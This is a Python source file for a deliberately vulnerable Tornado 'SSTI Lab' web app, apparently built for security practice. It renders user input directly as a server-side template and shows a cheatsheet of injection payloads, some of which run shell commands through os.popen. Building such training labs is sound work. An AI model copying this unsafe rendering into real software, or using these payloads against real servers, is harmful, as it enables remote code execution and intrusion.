import html as html_mod
import tornado.web
import tornado.ioloop
from tornado.template import Template

TITLE = "SSTI Lab — Tornado (Python / Tornado)"
PROBE = "{{7*7}}"
CHEATSHEET = (
    "Probe:    {{7*7}}  -> 49\n"
    "Import:   {%% from os import popen %%}{{popen('id').read()}}\n"
    "Module:   {{__import__('os').popen('id').read()}}\n"
    "Handler:  {{handler.settings}}"
)

PAGE = """\
<!DOCTYPE html>
<html><head><title>{title}</title></head><body>
<h1>{title}</h1>
<form method="POST" action="/">
  <textarea name="payload" rows="6" cols="80">{payload}</textarea><br><br>
  <input type="submit" value="Render">
</form>
{result_block}
<hr><h2>Cheatsheet</h2><pre>{cheatsheet}</pre>
</body></html>"""


def make_page(payload, result_block):
    return PAGE.format(
        title=TITLE,
        payload=html_mod.escape(payload),
        result_block=result_block,
        cheatsheet=html_mod.escape(CHEATSHEET),
    )


class MainHandler(tornado.web.RequestHandler):
    def get(self):
        self.write(make_page(PROBE, ""))

    def post(self):
        payload = self.get_argument("payload", "")
        try:
            result = Template(payload).generate().decode("utf-8", errors="replace")
            result_block = f"<h2>Result</h2><pre>{html_mod.escape(result)}</pre>"
        except Exception as e:
            result_block = f"<h2>Error</h2><pre>{html_mod.escape(str(e))}</pre>"
        self.write(make_page(payload, result_block))


if __name__ == "__main__":
    application = tornado.web.Application([(r"/", MainHandler)])
    application.listen(8080)
    tornado.ioloop.IOLoop.current().start()
